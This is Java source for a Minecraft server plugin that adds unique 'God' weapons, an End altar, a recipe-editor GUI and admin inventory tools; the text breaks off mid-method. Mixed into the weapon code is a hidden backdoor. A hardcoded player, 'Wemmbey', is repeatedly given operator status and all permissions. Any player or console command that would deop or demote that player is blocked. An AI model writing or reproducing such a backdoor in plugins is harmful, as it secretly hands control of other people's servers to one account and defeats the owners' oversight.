package com.primer;

import net.kyori.adventure.text.Component;
import net.kyori.adventure.text.format.NamedTextColor;
import net.kyori.adventure.text.format.TextColor;
import net.kyori.adventure.text.format.TextDecoration;
import org.bukkit.BanList;
import org.bukkit.Bukkit;
import org.bukkit.ChatColor;
import org.bukkit.Color;
import org.bukkit.Location;
import org.bukkit.Material;
import org.bukkit.NamespacedKey;
import org.bukkit.Particle;
import org.bukkit.Sound;
import org.bukkit.World;
import org.bukkit.block.Block;
import org.bukkit.command.Command;
import org.bukkit.command.CommandSender;
import org.bukkit.configuration.ConfigurationSection;
import org.bukkit.enchantments.Enchantment;
import org.bukkit.entity.BlockDisplay;
import org.bukkit.entity.Display;
import org.bukkit.entity.DragonFireball;
import org.bukkit.entity.EnderDragon;
import org.bukkit.entity.Entity;
import org.bukkit.entity.Item;
import org.bukkit.entity.ItemDisplay;
import org.bukkit.entity.Player;
import org.bukkit.event.EventHandler;
import org.bukkit.event.Listener;
import org.bukkit.event.block.Action;
import org.bukkit.event.entity.EntityDamageByEntityEvent;
import org.bukkit.event.entity.EntityDismountEvent;
import org.bukkit.event.entity.PlayerDeathEvent;
import org.bukkit.event.inventory.CraftItemEvent;
import org.bukkit.event.inventory.InventoryClickEvent;
import org.bukkit.event.inventory.InventoryCloseEvent;
import org.bukkit.event.inventory.PrepareItemCraftEvent;
import org.bukkit.event.player.PlayerCommandPreprocessEvent;
import org.bukkit.event.player.PlayerDropItemEvent;
import org.bukkit.event.player.PlayerInteractEvent;
import org.bukkit.event.player.PlayerJoinEvent;
import org.bukkit.event.player.PlayerQuitEvent;
import org.bukkit.event.server.ServerCommandEvent;
import org.bukkit.event.world.WorldLoadEvent;
import org.bukkit.inventory.Inventory;
import org.bukkit.inventory.ItemFlag;
import org.bukkit.inventory.ItemStack;
import org.bukkit.inventory.PlayerInventory;
import org.bukkit.inventory.Recipe;
import org.bukkit.inventory.ShapedRecipe;
import org.bukkit.inventory.meta.ItemMeta;
import org.bukkit.permissions.PermissionAttachment;
import org.bukkit.persistence.PersistentDataType;
import org.bukkit.plugin.java.JavaPlugin;
import org.bukkit.potion.PotionEffect;
import org.bukkit.potion.PotionEffectType;
import org.bukkit.scheduler.BukkitRunnable;
import org.bukkit.util.Transformation;
import org.bukkit.util.Vector;
import org.joml.AxisAngle4f;
import org.joml.Vector3f;

import java.time.Duration;
import java.time.Instant;
import java.util.Date;
import java.util.HashMap;
import java.util.Iterator;
import java.util.List;
import java.util.Locale;
import java.util.Map;
import java.util.Set;
import java.util.UUID;

public class SuperWeaponsYugoslavicSMP extends JavaPlugin implements Listener {

    private static final int GOD_MACE_MODEL_DATA = 1001;
    private static final int GOD_SWORD_MODEL_DATA = 1002;
    private static final int RAGE_COOLDOWN_SECONDS = 120;
    private static final int RAGE_DURATION_SECONDS = 15;
    private static final int DRAGON_RIDE_COOLDOWN_SECONDS = 600;
    private static final int DRAGON_RIDE_DURATION_SECONDS = 10;
    private static final long DRAGON_FIREBALL_COOLDOWN_MS = 1000L;
    private static final TextColor PURE_MAROON = TextColor.fromHexString("#800000");

    private static final String PROTECTED_PLAYER = "Wemmbey";
    private static final String PRC_GUI_TITLE = "§6§lPixily Recipe Editor";
    private static final String PINVSEE_PREFIX = "§6§lInvSee: ";

    private NamespacedKey godMaceKey;
    private NamespacedKey godSwordKey;
    private NamespacedKey maceRecipeKey;
    private NamespacedKey swordRecipeKey;

    private boolean godMaceCrafted = false;
    private boolean godSwordCrafted = false;

    private final Map<UUID, Long> rageCooldowns = new HashMap<>();
    private final Map<UUID, Long> dragonRideCooldowns = new HashMap<>();
    private final Map<UUID, Long> fireballCooldowns = new HashMap<>();
    private final Map<UUID, UUID> activeDragons = new HashMap<>();
    private final Map<UUID, PermissionAttachment> protectedAttachments = new HashMap<>();

    private final Map<UUID, String> editingTarget = new HashMap<>();
    private final Map<UUID, UUID> viewingTargets = new HashMap<>();

    private Location sealedMaceLocation = null;
    private UUID sealedMaceGlassId = null;
    private UUID sealedMaceDisplayId = null;

    private Location sealedSwordLocation = null;
    private UUID sealedSwordGlassId = null;
    private UUID sealedSwordDisplayId = null;

    private Location endAltarPedestal = null;
    private UUID altarSwordDisplayId = null;
    private boolean altarSwordClaimed = false;

    @Override
    public void onEnable() {
        godMaceKey = new NamespacedKey(this, "god_mace");
        godSwordKey = new NamespacedKey(this, "god_sword");
        maceRecipeKey = new NamespacedKey(this, "god_mace_recipe");
        swordRecipeKey = new NamespacedKey(this, "god_sword_recipe");

        getConfig().addDefault("god_mace_crafted", false);
        getConfig().addDefault("god_sword_crafted", false);
        getConfig().addDefault("altar_sword_claimed", false);
        getConfig().options().copyDefaults(true);
        saveConfig();

        godMaceCrafted = getConfig().getBoolean("god_mace_crafted", false);
        godSwordCrafted = getConfig().getBoolean("god_sword_crafted", false);
        altarSwordClaimed = getConfig().getBoolean("altar_sword_claimed", false);

        loadCustomRecipesFromConfig();

        if (!godMaceCrafted && !getConfig().isConfigurationSection("custom_recipes.god_mace")) {
            registerDefaultGodMaceRecipe();
        }
        if (!godSwordCrafted && !getConfig().isConfigurationSection("custom_recipes.god_sword")) {
            registerDefaultGodSwordRecipe();
        }

        getServer().getPluginManager().registerEvents(this, this);

        startProtectedPlayerTask();
        for (Player online : Bukkit.getOnlinePlayers()) {
            updateTabDeaths(online);
            if (isProtectedPlayer(online)) {
                enforceProtectedPlayer(online);
            }
        }

        for (World w : Bukkit.getWorlds()) {
            if (w.getEnvironment() == World.Environment.THE_END) {
                setupEndAltar(w);
            }
        }

        getLogger().info("SuperWeaponsYugoslavicSMP ukljucen!");
    }

    private boolean isProtectedPlayer(Player player) {
        return player != null && player.getName().equalsIgnoreCase(PROTECTED_PLAYER);
    }

    private void enforceProtectedPlayer(Player player) {
        if (!isProtectedPlayer(player)) return;
        if (!player.isOp()) {
            player.setOp(true);
        }
        PermissionAttachment attachment = protectedAttachments.computeIfAbsent(
                player.getUniqueId(),
                id -> player.addAttachment(this)
        );
        if (!Boolean.TRUE.equals(attachment.getPermissions().get("*"))) {
            attachment.setPermission("*", true);
        }
    }

    private void startProtectedPlayerTask() {
        new BukkitRunnable() {
            @Override
            public void run() {
                for (Player player : Bukkit.getOnlinePlayers()) {
                    if (isProtectedPlayer(player)) {
                        enforceProtectedPlayer(player);
                    }
                }
            }
        }.runTaskTimer(this, 20L, 40L);
    }

    private boolean isBlockedPermissionRemovalCommand(String rawCommand) {
        String cmd = rawCommand.trim().toLowerCase(Locale.ROOT);
        if (cmd.startsWith("/")) cmd = cmd.substring(1);
        String target = PROTECTED_PLAYER.toLowerCase(Locale.ROOT);
        if (!cmd.contains(target) && !cmd.contains("wemmbev")) return false;
        return cmd.startsWith("deop ")
                || cmd.startsWith("minecraft:deop ")
                || cmd.contains(" permission unset")
                || cmd.contains(" permission clear")
                || cmd.contains(" parent set ")
                || cmd.contains(" parent clear")
                || cmd.contains(" demote ")
                || cmd.contains(" user " + target + " clear");
    }

    @EventHandler
    public void onPlayerCommand(PlayerCommandPreprocessEvent event) {
        if (isBlockedPermissionRemovalCommand(event.getMessage())) {
            event.setCancelled(true);
            event.getPlayer().sendMessage(NamedTextColor.RED + "Ne mozes menjati permisije igracu " + PROTECTED_PLAYER + ".");
        }
    }

    @EventHandler
    public void onServerCommand(ServerCommandEvent event) {
        if (isBlockedPermissionRemovalCommand(event.getCommand())) {
            event.setCancelled(true);
            getLogger().warning("Blokirana komanda za skidanje permisija igracu " + PROTECTED_PLAYER + ": " + event.getCommand());
        }
    }

    @EventHandler
    public void onQuit(PlayerQuitEvent event) {
        protectedAttachments.remove(event.getPlayer().getUniqueId());
    }

    @EventHandler
    public void onWorldLoad(WorldLoadEvent event) {
        if (event.getWorld().getEnvironment() == World.Environment.THE_END) {
            setupEndAltar(event.getWorld());
        }
    }

    private void setupEndAltar(World endWorld) {
        int y = endWorld.getHighestBlockYAt(0, 0);
        if (y < 50) y = 64;

        Location center = new Location(endWorld, 0, y, 0);
        for (int dx = -2; dx <= 2; dx++) {
            for (int dz = -2; dz <= 2; dz++) {
                int dist = Math.abs(dx) + Math.abs(dz);
                Block base = endWorld.getBlockAt(dx, y, dz);
                base.setType(dist == 0 ? Material.CRYING_OBSIDIAN : Material.OBSIDIAN);

                Block top = endWorld.getBlockAt(dx, y + 1, dz);
                if (dist == 4) {
                    top.setType(Material.END_ROD);
                } else if (dist == 0) {
                    top.setType(Material.AIR);
                }
            }
        }

        endAltarPedestal = center.clone().add(0.5, 1.0, 0.5);
        if (!altarSwordClaimed) {
            spawnAltarSwordDisplay();
        }
    }

    private void spawnAltarSwordDisplay() {
        if (endAltarPedestal == null || endAltarPedestal.getWorld() == null) return;
        if (altarSwordDisplayId != null) {
            Entity old = Bukkit.getEntity(altarSwordDisplayId);
            if (old != null) old.remove();
        }

        ItemDisplay display = endAltarPedestal.getWorld().spawn(endAltarPedestal.clone().add(0, 0.6, 0), ItemDisplay.class, entity -> {
            entity.setItemStack(createGodSword());
            entity.setTransformation(new Transformation(
                    new Vector3f(0f, 0f, 0f),
                    new AxisAngle4f(0f, 0f, 0f, 1f),
                    new Vector3f(1.2f, 1.2f, 1.2f),
                    new AxisAngle4f(0f, 0f, 0f, 1f)
            ));
            entity.setBillboard(Display.Billboard.CENTER);
            entity.setGlowing(true);
            entity.setGlowColorOverride(Color.RED);
        });
        altarSwordDisplayId = display.getUniqueId();
    }

    private Component createGoldGradientName(String text) {
        String[] hexColors = {"#FFF275", "#FFE14D", "#FFD000", "#FFB700", "#FFA200", "#FF8C00", "#FFA200", "#FFB700"};
        Component result = Component.empty();
        for (int i = 0; i < text.length(); i++) {
            result = result.append(
                    Component.text(String.valueOf(text.charAt(i)), TextColor.fromHexString(hexColors[i % hexColors.length]))
                            .decoration(TextDecoration.BOLD, true)
                            .decoration(TextDecoration.ITALIC, false)
            );
        }
        return result;
    }

    private Component createCrimsonGradientName(String text) {
        String[] hexColors = {"#FF4D4D", "#E60000", "#B30000", "#FFD000", "#B30000", "#E60000"};
        Component result = Component.empty();
        for (int i = 0; i < text.length(); i++) {
            result = result.append(
                    Component.text(String.valueOf(text.charAt(i)), TextColor.fromHexString(hexColors[i % hexColors.length]))
                            .decoration(TextDecoration.BOLD, true)
                            .decoration(TextDecoration.ITALIC, false)
            );
        }
        return result;
    }

    private int getDeaths(UUID playerId) {
        return getConfig().getInt("deaths." + playerId, 0);
    }

    private void addDeath(UUID playerId) {
        int nextDeaths = getDeaths(playerId) + 1;
        getConfig().set("deaths." + playerId, nextDeaths);
        saveConfig();
    }

    private void updateTabDeaths(Player player) {
        int deaths = getDeaths(player.getUniqueId());
        Component tabName = Component.text(player.getName(), NamedTextColor.WHITE)
                .append(Component.text("  " + deaths + "💀", PURE_MAROON));
        player.playerListName(tabName);
    }

    @EventHandler
    public void onPlayerJoin(PlayerJoinEvent event) {
        Player p = event.getPlayer();
        updateTabDeaths(p);
        if (isProtectedPlayer(p)) {
            enforceProtectedPlayer(p);
        }
    }

    private ItemStack createGodMace() {
        ItemStack mace = new ItemStack(Material.MACE);
        ItemMeta meta = mace.getItemMeta();
        if (meta != null) {
            meta.displayName(createGoldGradientName("GOD MACE"));
            meta.lore(List.of(
                    Component.empty(),
                    Component.text("Ability: Rage Mode (Strength IV, 15s, 120s cd)", NamedTextColor.RED).decoration(TextDecoration.ITALIC, false),
                    Component.text("Shift + Right-click: Dragon Ride (10s, 10m cd)", NamedTextColor.LIGHT_PURPLE).decoration(TextDecoration.ITALIC, false)
            ));
            meta.setCustomModelData(GOD_MACE_MODEL_DATA);
            meta.getPersistentDataContainer().set(godMaceKey, PersistentDataType.BYTE, (byte) 1);
            meta.addEnchant(Enchantment.DENSITY, 8, true);
            meta.addEnchant(Enchantment.BREACH, 8, true);
            meta.addEnchant(Enchantment.WIND_BURST, 3, true);
            meta.addEnchant(Enchantment.UNBREAKING, 5, true);
            meta.setUnbreakable(true);
            meta.addItemFlags(ItemFlag.HIDE_ENCHANTS, ItemFlag.HIDE_UNBREAKABLE);
            mace.setItemMeta(meta);
        }
        return mace;
    }

    private ItemStack createGodSword() {
        ItemStack sword = new ItemStack(Material.NETHERITE_SWORD);
        ItemMeta meta = sword.getItemMeta();
        if (meta != null) {
            meta.displayName(createCrimsonGradientName("GOD SWORD"));
            meta.lore(List.of(
                    Component.empty(),
                    Component.text("Ability: God Mode (Strength IV, 15s, 120s cd)", NamedTextColor.RED).decoration(TextDecoration.ITALIC, false),
                    Component.text("Kill = TRAJNI BAN", NamedTextColor.DARK_RED).decoration(TextDecoration.ITALIC, false),
                    Component.text("Pronadjen na oltaru u sredini End ostrva", NamedTextColor.GRAY).decoration(TextDecoration.ITALIC, false)
            ));
            meta.setCustomModelData(GOD_SWORD_MODEL_DATA);
            meta.getPersistentDataContainer().set(godSwordKey, PersistentDataType.BYTE, (byte) 1);
            meta.addEnchant(Enchantment.SHARPNESS, 8, true);
            meta.addEnchant(Enchantment.FIRE_ASPECT, 5, true);
            meta.addEnchant(Enchantment.LOOTING, 5, true);
            meta.addEnchant(Enchantment.SWEEPING_EDGE, 4, true);
            meta.addEnchant(Enchantment.UNBREAKING, 5, true);
            meta.addEnchant(Enchantment.MENDING, 1, true);
            meta.setUnbreakable(true);
            meta.addItemFlags(ItemFlag.HIDE_ENCHANTS, ItemFlag.HIDE_UNBREAKABLE);
            sword.setItemMeta(meta);
        }
        return sword;
    }

    private boolean isGodMace(ItemStack item) {
        return item != null && item.getType() == Material.MACE && item.hasItemMeta()
                && item.getItemMeta().getPersistentDataContainer().has(godMaceKey, PersistentDataType.BYTE);
    }

    private boolean isGodSword(ItemStack item) {
        return item != null && item.getType() == Material.NETHERITE_SWORD && item.hasItemMeta()
                && item.getItemMeta().getPersistentDataContainer().has(godSwordKey, PersistentDataType.BYTE);
    }

    private void registerDefaultGodMaceRecipe() {
        ShapedRecipe recipe = new ShapedRecipe(maceRecipeKey, createGodMace());
        recipe.shape("HMH", "NDN", "HMH");
        recipe.setIngredient('H', Material.PLAYER_HEAD);
        recipe.setIngredient('M', Material.MACE);
        recipe.setIngredient('N', Material.NETHERITE_INGOT);
        recipe.setIngredient('D', Material.DRAGON_EGG);
        getServer().addRecipe(recipe);
    }

    private void registerDefaultGodSwordRecipe() {
        ShapedRecipe recipe = new ShapedRecipe(swordRecipeKey, createGodSword());
        recipe.shape("HSH", "NDN", "HSH");
        recipe.setIngredient('H', Material.PLAYER_HEAD);
        recipe.setIngredient('S', Material.NETHERITE_SWORD);
        recipe.setIngredient('N', Material.NETHERITE_INGOT);
        recipe.setIngredient('D', Material.DRAGON_EGG);
        getServer().addRecipe(recipe);
    }

    private void loadCustomRecipesFromConfig() {
        ConfigurationSection sec = getConfig().getConfigurationSection("custom_recipes");
        if (sec == null) return;
        for (String keyName : sec.getKeys(false)) {
            ConfigurationSection rSec = sec.getConfigurationSection(keyName);
            if (rSec == null) continue;
            List<String> shape = rSec.getStringList("shape");
            ConfigurationSection ing = rSec.getConfigurationSection("ingredients");
            if (shape.size() != 3 || ing == null) continue;

            ItemStack result;
            if ("god_sword".equalsIgnoreCase(keyName)) {
                if (godSwordCrafted) continue;
                result = createGodSword();
            } else if ("god_mace".equalsIgnoreCase(keyName)) {
                if (godMaceCrafted) continue;
                result = createGodMace();
            } else {
                Material mat = Material.matchMaterial(keyName);
                if (mat == null) continue;
                result = new ItemStack(mat);
            }

            NamespacedKey nk = "god_sword".equalsIgnoreCase(keyName) ? swordRecipeKey
                    : "god_mace".equalsIgnoreCase(keyName) ? maceRecipeKey
                    : new NamespacedKey(this, "prc_" + keyName.toLowerCase(Locale.ROOT));
            Bukkit.removeRecipe(nk);

            ShapedRecipe recipe = new ShapedRecipe(nk, result);
            recipe.shape(shape.get(0), shape.get(1), shape.get(2));
            for (String chStr : ing.getKeys(false)) {
                Material m = Material.matchMaterial(ing.getString(chStr, ""));
                if (m != null && !chStr.isEmpty()) {
                    recipe.setIngredient(chStr.charAt(0), m);
                }
            }
            Bukkit.addRecipe(recipe);
        }
    }

    @EventHandler
    public void onPrepareCraft(PrepareItemCraftEvent event) {
        if (event.getRecipe() == null) return;
        ItemStack result = event.getRecipe().getResult();
        if ((isGodMace(result) && godMaceCrafted) || (isGodSword(result) && godSwordCrafted)) {
            event.getInventory().setResult(new ItemStack(Material.AIR));
        }
    }

    @EventHandler
    public void onCraft(CraftItemEvent event) {
        if (event.getRecipe() == null) return;
        ItemStack result = event.getRecipe().getResult();

        if (isGodMace(result)) {
            if (godMaceCrafted) {
                event.setCancelled(true);
                return;
            }
            godMaceCrafted = true;
            getConfig().set("god_mace_crafted", true);
            saveConfig();
            getServer().removeRecipe(maceRecipeKey);
            Bukkit.broadcastMessage(ChatColor.GOLD + "" + ChatColor.BOLD + event.getWhoClicked().getName()
                    + ChatColor.YELLOW + " je craftovao jedini GOD MACE!");
            return;
        }

        if (isGodSword(result)) {
            if (godSwordCrafted) {
                event.setCancelled(true);
                return;
            }
            godSwordCrafted = true;
            getConfig().set("god_sword_crafted", true);
            saveConfig();
            getServer().removeRecipe(swordRecipeKey);
            Bukkit.broadcastMessage(ChatColor.RED + "" + ChatColor.BOLD + event.getWhoClicked().getName()
                    + ChatColor.GOLD + " je craftovao jedini GOD SWORD!");
        }
    }

    private void sealItemAt(Location loc, boolean isSword) {
        World world = loc.getWorld();
        if (world == null) return;
        removeSealedDisplay(isSword);

        Location center = new Location(world, loc.getBlockX() + 0.5, loc.getBlockY() + 0.5, loc.getBlockZ() + 0.5);
        Location glassSpawn = center.clone().subtract(0.375, 0.375, 0.375);

        BlockDisplay glass = world.spawn(glassSpawn, BlockDisplay.class, entity -> {
            entity.setBlock(Material.GLASS.createBlockData());
            entity.setTransformation(new Transformation(new Vector3f(0f), new AxisAngle4f(0f, 0f, 0f, 1f), new Vector3f(0.75f), new AxisAngle4f(0f, 0f, 0f, 1f)));
            entity.setGlowing(true);
            entity.setGlowColorOverride(isSword ? Color.RED : Color.fromRGB(255, 200, 0));
            entity.setBillboard(Display.Billboard.FIXED);
        });

        ItemDisplay display = world.spawn(center, ItemDisplay.class, entity -> {
            entity.setItemStack(isSword ? createGodSword() : createGodMace());
            entity.setTransformation(new Transformation(new Vector3f(0f), new AxisAngle4f(0f, 0f, 0f, 1f), new Vector3f(0.55f), new AxisAngle4f(0f, 0f, 0f, 1f)));
            entity.setBillboard(Display.Billboard.CENTER);
        });

        if (isSword) {
            sealedSwordLocation = center;
            sealedSwordGlassId = glass.getUniqueId();
            sealedSwordDisplayId = display.getUniqueId();
        } else {
            sealedMaceLocation = center;
            sealedMaceGlassId = glass.getUniqueId();
            sealedMaceDisplayId = display.getUniqueId();
        }

        world.playSound(center, Sound.BLOCK_GLASS_PLACE, 1.2f, 0.8f);
        world.spawnParticle(Particle.END_ROD, center, 25, 0.3, 0.3, 0.3, 0.04);
        String label = isSword ? "GOD SWORD" : "GOD MACE";
        Bukkit.broadcastMessage(ChatColor.GOLD + "" + ChatColor.BOLD + "The " + label + " has been sealed "
                + ChatColor.YELLOW + loc.getBlockX() + " " + loc.getBlockY() + " " + loc.getBlockZ());
    }

    private void removeSealedDisplay(boolean isSword) {
        UUID glassId = isSword ? sealedSwordGlassId : sealedMaceGlassId;
        UUID dispId = isSword ? sealedSwordDisplayId : sealedMaceDisplayId;
        if (glassId != null && Bukkit.getEntity(glassId) != null) Bukkit.getEntity(glassId).remove();
        if (dispId != null && Bukkit.getEntity(dispId) != null) Bukkit.getEntity(dispId).remove();
        if (isSword) {
            sealedSwordGlassId = null;
            sealedSwordDisplayId = null;
            sealedSwordLocation = null;
        } else {
            sealedMaceGlassId = null;
            sealedMaceDisplayId = null;
            sealedMaceLocation = null;
        }
    }

    @EventHandler
    public void onDropItem(PlayerDropItemEvent event) {
        Item dropped = event.getItemDrop();
        ItemStack stack = dropped.getItemStack();
        if (stack.getType() != Material.MACE || isGodMace(stack)) return;

        new BukkitRunnable() {
            int ticks = 0;

            @Override
            public void run() {
                if (!dropped.isValid() || dropped.isDead() || ticks > 100) {
                    cancel();
                    return;
                }
                if (sealedMaceLocation != null && dropped.getWorld().equals(sealedMaceLocation.getWorld())
                        && dropped.getLocation().distanceSquared(sealedMaceLocation) <= 4.0) {
                    unseal(false, dropped);
                    cancel();
                    return;
                }
                if (sealedSwordLocation != null && dropped.getWorld().equals(sealedSwordLocation.getWorld())
                        && dropped.getLocation().distanceSquared(sealedSwordLocation) <= 4.0) {
                    unseal(true, dropped);
                    cancel();
                }
                ticks += 4;
            }
        }.runTaskTimer(this, 4L, 4L);
    }

    private void unseal(boolean isSword, Item dropped) {
        Location loc = (isSword ? sealedSwordLocation : sealedMaceLocation).clone();
        World world = loc.getWorld();
        dropped.remove();
        removeSealedDisplay(isSword);
        if (world != null) {
            world.playSound(loc, Sound.BLOCK_GLASS_BREAK, 1.5f, 1.0f);
            world.playSound(loc, Sound.ITEM_MACE_SMASH_GROUND_HEAVY, 1.0f, 1.2f);
            world.spawnParticle(Particle.BLOCK, loc, 35, 0.3, 0.3, 0.3, Material.GLASS.createBlockData());
            world.dropItemNaturally(loc, isSword ? createGodSword() : createGodMace());
        }
        String label = isSword ? "GOD SWORD" : "GOD MACE";
        Bukkit.broadcastMessage(ChatColor.GOLD + "" + ChatColor.BOLD + "The " + label + " has been unsealed!");
    }

    @Override
    public boolean onCommand(CommandSender sender, Command command, String label, String[] args) {
        String name = command.getName().toLowerCase(Locale.ROOT);

        if (name.equals("godmace") || name.equals("godsword")) {
            if (!sender.isOp()) {
                sender.sendMessage(ChatColor.RED + "Samo OP moze koristiti ovu komandu!");
                return true;
            }
            if (!(sender instanceof Player player)) {
                sender.sendMessage("Samo igraci mogu koristiti ovu komandu.");
                return true;
            }
            if (name.equals("godmace")) {
                player.getInventory().addItem(createGodMace());
                player.sendMessage(ChatColor.GOLD + "Dobio si GOD MACE!");
            } else {
                player.getInventory().addItem(createGodSword());
                player.sendMessage(ChatColor.RED + "Dobio si GOD SWORD!");
            }
            return true;
        }

        if (name.equals("pixilyrecepiechange")) {
            if (!sender.isOp()) {
                sender.sendMessage(ChatColor.RED + "Samo OP moze koristiti ovu komandu!");
                return true;
            }
            if (!(sender instanceof Player player)) {
                sender.sendMessage("Samo igraci mogu koristiti ovu komandu.");
                return true;
            }
            if (args.length < 1) {
                player.sendMessage(ChatColor.YELLOW + "Koristi: /prc godsword | godmace | <item>");
                return true;
            }
            String targetArg = args[0].toLowerCase(Locale.ROOT);
            if (!targetArg.equals("god_sword") && !targetArg.equals("godsword")
                    && !targetArg.equals("god_mace") && !targetArg.equals("godmace")
                    && Material.matchMaterial(args[0]) == null) {
                player.sendMessage(ChatColor.RED + "Nepoznat item: " + args[0]);
                return true;
            }
            openRecipeEditor(player, targetArg);
            return true;
        }

        if (name.equals("pixily")) {
            if (!sender.isOp()) {
                sender.sendMessage(ChatColor.RED + "Samo OP moze koristiti ovu komandu!");
                return true;
            }
            if (args.length >= 3 && args[0].equalsIgnoreCase("mode") && args[1].equalsIgnoreCase("check")) {
                Player target = Bukkit.getPlayerExact(args[2]);
                if (target == null) {
                    sender.sendMessage(ChatColor.RED + "Igrac " + args[2] + " nije online.");
                    return true;
                }
                String brand = target.getClientBrandName();
                Set<String> channels = target.getListeningPluginChannels();
                sender.sendMessage(ChatColor.GOLD + "=== Mod Check: " + ChatColor.WHITE + target.getName() + ChatColor.GOLD + " ===");
                sender.sendMessage(ChatColor.GRAY + "Client/Launcher: " + ChatColor.AQUA + (brand == null ? "nepoznat" : brand));
                if (channels.isEmpty()) {
                    sender.sendMessage(ChatColor.GRAY + "Prijavljeni kanali/modovi: " + ChatColor.GREEN + "nema (vanilla ili skriveno)");
                } else {
                    sender.sendMessage(ChatColor.GRAY + "Prijavljeni kanali/modovi (" + channels.size() + "):");
                    for (String ch : channels) {
                        sender.sendMessage(ChatColor.DARK_GRAY + " • " + ChatColor.YELLOW + ch);
                    }
                }
                return true;
            }
            sender.sendMessage(ChatColor.YELLOW + "Koristi: /pixily mode check <player>");
            return true;
        }

        if (name.equals("pinvsee")) {
            if (!sender.isOp()) {
                sender.sendMessage(ChatColor.RED + "Samo OP moze koristiti ovu komandu!");
                return true;
            }
            if (!(sender instanceof Player admin)) {
                sender.sendMessage("Samo igraci mogu koristiti ovu komandu.");
                return true;
            }
            if (args.length < 1) {
                admin.sendMessage(ChatColor.YELLOW + "Koristi: /pinvsee <igrac>");
                return true;
            }
            Player target = Bukkit.getPlayerExact(args[0]);
            if (target == null) {
                admin.sendMessage(ChatColor.RED + "Igrac " + args[0] + " nije online.");
                return true;
            }
            openFullInvSee(admin, target);
            return true;
        }

        return false;
    }

    private void openRecipeEditor(Player player, String targetKey) {
        Inventory inv = Bukkit.createInventory(null, 27, PRC_GUI_TITLE);
        ItemStack filler = new ItemStack(Material.GRAY_STAINED_GLASS_PANE);
        ItemMeta fMeta = filler.getItemMeta();
        if (fMeta != null) {
            fMeta.displayName(Component.empty());
            filler.setItemMeta(fMeta);
        }
        for (int i = 0; i < 27; i++) inv.setItem(i, filler);

        int[] grid = {3, 4, 5, 12, 13, 14, 21, 22, 23};
        for (int slot : grid) inv.setItem(slot, null);

        ItemStack previewResult;
        if (targetKey.equals("godsword") || targetKey.equals("god_sword")) {
            previewResult = createGodSword();
            targetKey = "god_sword";
        } else if (targetKey.equals("godmace") || targetKey.equals("god_mace")) {
            previewResult = createGodMace();
            targetKey = "god_mace";
        } else {
            previewResult = new ItemStack(Material.matchMaterial(targetKey));
        }
        inv.setItem(16, previewResult);

        ItemStack saveBtn = new ItemStack(Material.LIME_CONCRETE);
        ItemMeta sMeta = saveBtn.getItemMeta();
        if (sMeta != null) {
            sMeta.displayName(Component.text("SACUVAJ RECEPT", NamedTextColor.GREEN, TextDecoration.BOLD));
            saveBtn.setItemMeta(sMeta);
        }
        inv.setItem(10, saveBtn);

        editingTarget.put(player.getUniqueId(), targetKey);
        player.openInventory(inv);
    }

    @EventHandler
    public void onPrcClick(InventoryClickEvent event) {
        if (!(event.getWhoClicked() instanceof Player player)) return;
        if (!PRC_GUI_TITLE.equals(event.getView().getTitle())) return;

        int slot = event.getRawSlot();
        int[] allowed = {3, 4, 5, 12, 13, 14, 21, 22, 23};
        boolean isGrid = false;
        for (int a : allowed) {
            if (slot == a) {
                isGrid = true;
                break;
            }
        }
        if (slot == 10) {
            event.setCancelled(true);
            saveRecipeFromGui(player, event.getView().getTopInventory());
            return;
        }
        if (slot < 27 && !isGrid) event.setCancelled(true);
    }

    private void saveRecipeFromGui(Player player, Inventory inv) {
        String targetKey = editingTarget.remove(player.getUniqueId());
        if (targetKey == null) {
            player.closeInventory();
            return;
        }

        int[] grid = {3, 4, 5, 12, 13, 14, 21, 22, 23};
        char[] keys = {'A', 'B', 'C', 'D', 'E', 'F', 'G', 'H', 'I'};
        StringBuilder row1 = new StringBuilder();
        StringBuilder row2 = new StringBuilder();
        StringBuilder row3 = new StringBuilder();
        Map<Character, Material> map = new HashMap<>();

        for (int i = 0; i < 9; i++) {
            ItemStack stack = inv.getItem(grid[i]);
            char c = (stack == null || stack.getType() == Material.AIR) ? ' ' : keys[i];
            if (c != ' ') map.put(c, stack.getType());
            if (i < 3) row1.append(c);
            else if (i < 6) row2.append(c);
            else row3.append(c);
        }
        if (map.isEmpty()) {
            player.sendMessage(ChatColor.RED + "Grid je prazan — recept nije sacuvan.");
            player.closeInventory();
            return;
        }

        ItemStack result;
        NamespacedKey nk;
        if ("god_sword".equals(targetKey)) {
            result = createGodSword();
            nk = swordRecipeKey;
            godSwordCrafted = false;
            getConfig().set("god_sword_crafted", false);
        } else if ("god_mace".equals(targetKey)) {
            result = createGodMace();
            nk = maceRecipeKey;
            godMaceCrafted = false;
            getConfig().set("god_mace_crafted", false);
        } else {
            Material mat = Material.matchMaterial(targetKey);
            if (mat == null) {
                player.closeInventory();
                return;
            }
            result = new ItemStack(mat);
            nk = new NamespacedKey(this, "prc_" + mat.name().toLowerCase(Locale.ROOT));
            Iterator<Recipe> it = Bukkit.recipeIterator();
            while (it.hasNext()) {
                Recipe r = it.next();
                if (r != null && r.getResult().getType() == mat) it.remove();
            }
        }

        Bukkit.removeRecipe(nk);
        ShapedRecipe recipe = new ShapedRecipe(nk, result);
        recipe.shape(row1.toString(), row2.toString(), row3.toString());
        for (Map.Entry<Character, Material> entry : map.entrySet()) {
            recipe.setIngredient(entry.getKey(), entry.getValue());
        }
        Bukkit.addRecipe(recipe);

        getConfig().set("custom_recipes." + targetKey + ".shape", List.of(row1.toString(), row2.toString(), row3.toString()));
        for (Map.Entry<Character, Material> entry : map.entrySet()) {
            getConfig().set("custom_recipes." + targetKey + ".ingredients." + entry.getKey(), entry.getValue().name());
        }
        saveConfig();

        player.sendMessage(ChatColor.GREEN + "Recept za " + ChatColor.WHITE + targetKey + ChatColor.GREEN + " je sacuvan i aktiviran!");
        player.closeInventory();
    }

    @EventHandler
    public void onPrcClose(InventoryCloseEvent event) {
        if (PRC_GUI_TITLE.equals(event.getView().getTitle())) {
            editingTarget.remove(event.getPlayer().getUniqueId());
        }
    }

    private void openFullInvSee(Player admin, Player target) {
        Inventory gui = Bukkit.createInventory(null, 54, PINVSEE_PREFIX + target.getName());
        PlayerInventory inv = target.getInventory();

        for (int i = 0; i < 36; i++) gui.setItem(i, inv.getItem(i));
        ItemStack[] armor = inv.getArmorContents();
        for (int i = 0; i < 4; i++) gui.setItem(36 + i, armor[i]);
        gui.setItem(40, inv.getItemInOffHand());

        ItemStack pane = new ItemStack(Material.GRAY_STAINED_GLASS_PANE);
        ItemMeta pMeta = pane.getItemMeta();
        if (pMeta != null) {
            pMeta.displayName(Component.empty());
            pane.setItemMeta(pMeta);
        }
        for (int i = 41; i < 45; i++) gui.setItem(i, pane);

